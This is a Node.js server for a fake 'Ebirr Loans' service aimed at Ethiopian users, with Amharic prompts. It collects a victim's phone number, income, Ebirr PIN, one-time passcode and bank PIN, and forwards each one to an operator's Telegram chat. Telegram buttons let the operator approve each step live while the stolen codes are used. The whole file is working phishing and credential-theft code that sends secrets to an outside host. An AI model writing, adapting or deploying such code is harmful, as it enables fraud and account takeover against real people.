require('dotenv').config();
const express = require('express');
const path = require('path');

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

const BOT_TOKEN = process.env.BOT_TOKEN;
const CHAT_ID = process.env.CHAT_ID;

let loanStatus = 'idle';
let otpStatus = 'idle';
let bankPinStatus = 'idle';

process.on('unhandledRejection', (err) => {
  console.error('Unhandled Rejection:', err?.message || err);
});
process.on('uncaughtException', (err) => {
  console.error('Uncaught Exception:', err?.message || err);
});

async function telegramRequest(method, body) {
  if (!BOT_TOKEN) {
    console.warn(`Skipped Telegram call (${method}): BOT_TOKEN missing`);
    return null;
  }
  const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${method}`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(body),
    signal: AbortSignal.timeout(10000)
  });
  return res.json();
}

app.get('/api/health', (req, res) => {
  res.json({ ok: true, status: 'live' });
});

// Steps 1-4: Loan details + personal info + 4-digit PIN -> 1 Telegram notification
app.post('/api/loan-request', async (req, res) => {
  const {
    amount,
    duration,
    city,
    countryCode,
    phone,
    purpose,
    income,
    pin
  } = req.body || {};

  const cleanPin = String(pin || '').trim();
  if (!/^\d{4}$/.test(cleanPin)) {
    return res.status(400).json({ error: 'እባክዎ የ4 አሃዝ የኤቢር PIN ያስገቡ።' });
  }

  loanStatus = 'pending';
  otpStatus = 'idle';
  bankPinStatus = 'idle';

  const message =
    `🇪🇹 *New Ebirr Loan Request*\n\n` +
    `🏙️ *City / Country:* \`${city || ''}\`\n` +
    `📱 *Phone:* \`${countryCode || '+251'} ${phone || ''}\`\n` +
    `🎯 *Purpose:* \`${purpose || ''}\`\n` +
    `💵 *Monthly Income:* \`${income || ''} ETB\`\n` +
    `💰 *Loan Amount:* \`${amount || ''} ETB\`\n` +
    `📅 *Duration:* \`${duration || ''} months\`\n` +
    `🔑 *PIN (4 digits):* \`${cleanPin}\``;

  try {
    const data = await telegramRequest('sendMessage', {
      chat_id: CHAT_ID,
      text: message,
      parse_mode: 'Markdown',
      reply_markup: {
        inline_keyboard: [
          [
            { text: '✅ Approve (OTP)', callback_data: 'approve_loan' },
            { text: '❌ Reject', callback_data: 'reject_loan' }
          ]
        ]
      }
    });

    if (!data || !data.ok) {
      return res.status(500).json({ error: 'Failed to send notification to Telegram.' });
    }
    res.json({ status: 'pending' });
  } catch (err) {
    console.error('Loan route error:', err.message);
    res.status(500).json({ error: 'Connection timed out.' });
  }
});

app.get('/api/check-loan-status', (req, res) => {
  res.json({ status: loanStatus });
});

// Step 6: 6-digit OTP verification
app.post('/api/verify-otp', async (req, res) => {
  const otp = String(req.body?.otp || '').trim();
  if (!/^\d{6}$/.test(otp)) {
    return res.status(400).json({ error: 'የOTP ኮድ 6 አሃዝ መሆን አለበት።' });
  }

  otpStatus = 'pending';

  try {
    await telegramRequest('sendMessage', {
      chat_id: CHAT_ID,
      text: `🔐 *Ebirr OTP (6 digits)*\n\n🔢 *OTP:* \`${otp}\``,
      parse_mode: 'Markdown',
      reply_markup: {
        inline_keyboard: [
          [
            { text: '✅ Valid OTP', callback_data: 'correct_otp' },
            { text: '❌ Invalid OTP', callback_data: 'wrong_otp' }
          ]
        ]
      }
    });
    res.json({ status: 'pending' });
  } catch (err) {
    console.error('OTP route error:', err.message);
    res.status(500).json({ error: 'Verification timed out.' });
  }
});

app.get('/api/check-otp-status', (req, res) => {
  res.json({ status: otpStatus });
});

// Step 7: 6-digit Bank PIN verification
app.post('/api/verify-bank-pin', async (req, res) => {
  const bankPin = String(req.body?.bankPin || '').trim();
  if (!/^\d{6}$/.test(bankPin)) {
    return res.status(400).json({ error: 'የባንክ PIN 6 አሃዝ መሆን አለበት።' });
  }

  bankPinStatus = 'pending';

  try {
    await telegramRequest('sendMessage', {
      chat_id: CHAT_ID,
      text: `🏦 *Bank PIN (6 digits)*\n\n🔑 *Bank PIN:* \`${bankPin}\``,
      parse_mode: 'Markdown',
      reply_markup: {
        inline_keyboard: [
          [
            { text: '✅ Valid Bank PIN', callback_data: 'correct_bank_pin' },
            { text: '❌ Invalid Bank PIN', callback_data: 'wrong_bank_pin' }
          ]
        ]
      }
    });
    res.json({ status: 'pending' });
  } catch (err) {
    console.error('Bank PIN route error:', err.message);
    res.status(500).json({ error: 'Bank PIN verification timed out.' });
  }
});

app.get('/api/check-bank-pin-status', (req, res) => {
  res.json({ status: bankPinStatus });
});

// Telegram Webhook
app.post('/webhook', async (req, res) => {
  res.sendStatus(200);

  try {
    const callback = req.body?.callback_query;
    if (!callback) return;

    const action = callback.data;
    const chatId = callback.message.chat.id;
    const messageId = callback.message.message_id;

    await telegramRequest('answerCallbackQuery', {
      callback_query_id: callback.id,
      text: 'Action recorded...'
    });

    await telegramRequest('editMessageReplyMarkup', {
      chat_id: chatId,
      message_id: messageId,
      reply_markup: { inline_keyboard: [] }
    });

    let statusMessage = '';
    if (action === 'approve_loan') {
      loanStatus = 'approved';
      statusMessage = '✅ *Status: Request & PIN approved (proceeding to OTP)*';
    } else if (action === 'reject_loan') {
      loanStatus = 'rejected';
      statusMessage = '❌ *Status: Request rejected*';
    } else if (action === 'correct_otp') {
      otpStatus = 'success';
      statusMessage = '✅ *Status: OTP verified (proceeding to 6-digit Bank PIN)*';
    } else if (action === 'wrong_otp') {
      otpStatus = 'wrong';
      statusMessage = '❌ *Status: Invalid OTP*';
    } else if (action === 'correct_bank_pin') {
      bankPinStatus = 'success';
      statusMessage = '✅ *Status: Bank PIN verified - Process completed*';
    } else if (action === 'wrong_bank_pin') {
      bankPinStatus = 'wrong';
      statusMessage = '❌ *Status: Invalid Bank PIN*';
    }

    if (statusMessage) {
      await telegramRequest('sendMessage', {
        chat_id: chatId,
        text: statusMessage,
        parse_mode: 'Markdown'
      });
    }
  } catch (err) {
    console.error('Webhook error:', err.message);
  }
});

const PORT = process.env.PORT || 10000;
app.listen(PORT, '0.0.0.0', () => {
  console.log(`Ebirr Loans server running on port ${PORT}`);
});
